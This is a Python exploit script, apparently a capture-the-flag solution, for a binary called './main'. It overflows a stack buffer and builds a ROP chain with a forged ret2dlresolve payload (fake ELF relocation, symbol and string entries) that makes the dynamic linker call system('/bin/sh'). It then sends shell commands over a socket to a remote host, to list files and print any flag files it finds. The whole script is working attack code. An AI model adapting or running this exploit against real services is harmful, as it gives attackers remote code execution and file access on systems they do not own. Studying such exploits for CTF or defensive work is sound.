#!/usr/bin/env python3
import socket
import struct
import subprocess
import sys
import time


def p64(x):
    return struct.pack("<Q", x)


def p32(x):
    return struct.pack("<I", x)


def p16(x):
    return struct.pack("<H", x)


HOST = sys.argv[1] if len(sys.argv) > 1 else "local"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 0
LOCAL = HOST == "local"

BIN = "./main"

# ---------- binary constants ----------
OFFSET = 56

POP_RDI = 0x4011d6
POP_RSI = 0x4011d8
POP_RDX = 0x4011da
RET     = 0x40101a

READ_PLT = 0x4010e0
PLT0     = 0x401020
MAIN     = 0x4011dc

# ---------- ELF dynamic structures ----------
JMPREL = 0x400600
DYNSYM = 0x4003d8
DYNSTR = 0x4004e0

# Writable mapped memory behind .bss
DATA = 0x404800

fake_rela = DATA
fake_sym  = DATA + 0x18
fake_str  = DATA + 0x30
binsh     = DATA + 0x38

# Dynamic resolver will write resolved system() address here.
write_addr = DATA + 0x300

reloc_index = (fake_rela - JMPREL) // 24
sym_index   = (fake_sym - DYNSYM) // 24
st_name     = fake_str - DYNSTR

# R_X86_64_JUMP_SLOT = 7
r_info = (sym_index << 32) | 7

assert (fake_rela - JMPREL) % 24 == 0
assert (fake_sym - DYNSYM) % 24 == 0

# ---------- fake ret2dlresolve payload ----------
fake = b""

# Elf64_Rela:
# typedef struct {
#   Elf64_Addr r_offset;
#   Elf64_Xword r_info;
#   Elf64_Sxword r_addend;
# } Elf64_Rela;
fake += p64(write_addr)
fake += p64(r_info)
fake += p64(0)

# Elf64_Sym:
# typedef struct {
#   Elf64_Word st_name;
#   unsigned char st_info;
#   unsigned char st_other;
#   Elf64_Section st_shndx;
#   Elf64_Addr st_value;
#   Elf64_Xword st_size;
# } Elf64_Sym;
fake += p32(st_name)
fake += bytes([0x12, 0])   # STB_GLOBAL | STT_FUNC
fake += p16(0)
fake += p64(0)
fake += p64(0)

fake += b"system\x00"
fake += b"X"               # padding: /bin/sh starts at DATA+0x38
fake += b"/bin/sh\x00"

fake = fake.ljust(0x100, b"\x00")

# ---------- stage 1 ROP ----------
stage1 = b"A" * OFFSET

# read(0, DATA, len(fake))
stage1 += p64(POP_RDI) + p64(0)
stage1 += p64(POP_RSI) + p64(DATA)
stage1 += p64(POP_RDX) + p64(len(fake))
stage1 += p64(READ_PLT)

# system("/bin/sh") via dynamic linker
stage1 += p64(POP_RDI) + p64(binsh)

# Critical: stack alignment before entering resolver/system.
stage1 += p64(RET)

# Jump to PLT0 resolver stub.
# Stack after PLT0 sees reloc_index, like a normal lazy binding call.
stage1 += p64(PLT0)
stage1 += p64(reloc_index)

# Return here after shell exits.
stage1 += p64(MAIN)

# Program writes a trailing NUL at the last byte read;
# this byte is intentionally sacrificial.
stage1 += b"Z"


def recv_for(s, seconds=5.0):
    s.setblocking(False)
    end = time.time() + seconds
    out = b""

    while time.time() < end:
        try:
            chunk = s.recv(4096)
            if not chunk:
                break
            out += chunk
            # Không rút timeout xuống 0.15s nữa.
            # Remote có thể delay output.
        except BlockingIOError:
            time.sleep(0.03)

    s.setblocking(True)
    return out


def run_local():
    p = subprocess.Popen(
        [BIN],
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
    )

    time.sleep(0.05)
    p.stdin.write(stage1)
    p.stdin.flush()

    time.sleep(0.05)
    p.stdin.write(fake)
    p.stdin.flush()

    time.sleep(0.1)
    p.stdin.write(b"id; echo SHELL_OK; exit\n")
    p.stdin.flush()

    time.sleep(0.5)

    try:
        p.stdin.close()
    except Exception:
        pass

    p.stdin = None
    out, err = p.communicate(timeout=2)

    print(out.decode("latin-1", errors="replace"))

    if err:
        print(err.decode("latin-1", errors="replace"), file=sys.stderr)


def run_remote():
    s = socket.create_connection((HOST, PORT), timeout=10)

    print(recv_for(s, 1.0).decode("latin-1", errors="replace"), end="")

    # Stage 1: overflow + ROP read(fake_dlresolve)
    s.sendall(stage1)
    time.sleep(0.4)

    # Stage 2: fake relocation/symbol/string
    s.sendall(fake)
    time.sleep(1.0)

    # Sau khi system("/bin/sh") chạy, gửi lệnh cho shell.
    cmd = (
        b"echo PWNED_START;"
        b"id;"
        b"pwd;"
        b"ls -la;"
        b"cat flag.txt 2>/dev/null;"
        b"cat ./flag 2>/dev/null;"
        b"cat /flag 2>/dev/null;"
        b"find / -maxdepth 3 -iname '*flag*' -type f 2>/dev/null -exec sh -c 'echo ===$1===; cat $1' sh {} \\;;"
        b"echo PWNED_END;"
        b"exit\n"
    )

    s.sendall(cmd)

    out = recv_for(s, 8.0)
    print(out.decode("latin-1", errors="replace"), end="")

    s.close()


def main():
    print(f"[*] stage1 length = {len(stage1)}")
    print(f"[*] fake dlresolve length = {len(fake)}")
    print(f"[*] reloc_index = {reloc_index:#x}")
    print(f"[*] sym_index = {sym_index:#x}")

    if LOCAL:
        run_local()
    else:
        run_remote()


if __name__ == "__main__":
    main()